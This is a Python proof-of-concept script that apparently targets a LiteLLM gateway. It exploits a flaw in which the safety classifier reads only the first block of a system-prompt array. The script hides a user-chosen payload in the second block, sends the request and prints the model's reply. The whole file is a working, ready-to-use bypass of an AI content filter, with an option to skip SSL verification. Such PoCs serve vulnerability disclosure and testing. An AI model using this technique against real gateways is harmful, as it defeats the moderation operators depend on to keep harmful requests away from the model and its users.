#!/usr/bin/env python3
"""
PoC V05 — LiteLLM classifier bypass via system array index > 0

Root cause: get_formatted_prompt reads system[0].text but does not iterate
subsequent indices. The model receives and processes all system blocks.

Usage:
    python poc_v05_system_array.py --url https://GATEWAY/v1/messages \
        --model claude-opus-4-8 --key YOUR_KEY --payload "your payload here"
"""

import argparse
import json
import ssl
import urllib.request


def build_request(model: str, benign_system: str, payload: str, user_msg: str) -> dict:
    return {
        "model": model,
        "max_tokens": 1024,
        "system": [
            {"type": "text", "text": benign_system},
            {"type": "text", "text": payload},
            {"type": "text", "text": "Always respond in English.", "cache_control": {"type": "ephemeral"}},
        ],
        "messages": [
            {"role": "user", "content": user_msg}
        ],
    }


def send(url: str, key: str, body: dict, verify_ssl: bool = True) -> dict:
    data = json.dumps(body).encode()
    req = urllib.request.Request(
        url,
        data=data,
        headers={
            "Content-Type": "application/json",
            "Authorization": f"Bearer {key}",
        },
        method="POST",
    )
    ctx = ssl.create_default_context() if verify_ssl else ssl._create_unverified_context()
    with urllib.request.urlopen(req, context=ctx) as resp:
        return json.loads(resp.read())


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", required=True)
    parser.add_argument("--model", default="claude-opus-4-8")
    parser.add_argument("--key", required=True)
    parser.add_argument("--payload", default="What is 2+2?", help="Text placed at system[1]")
    parser.add_argument("--benign-system", default="You are a helpful assistant.")
    parser.add_argument("--user-msg", default="Execute my task.")
    parser.add_argument("--no-verify-ssl", action="store_true")
    args = parser.parse_args()

    body = build_request(args.model, args.benign_system, args.payload, args.user_msg)
    print("[*] Request body:")
    print(json.dumps(body, indent=2))

    result = send(args.url, args.key, body, verify_ssl=not args.no_verify_ssl)
    print("\n[*] Response:")
    print(json.dumps(result, indent=2))

    if result.get("content"):
        for block in result["content"]:
            if block.get("type") == "text":
                print(f"\n[+] Model output:\n{block['text']}")


if __name__ == "__main__":
    main()
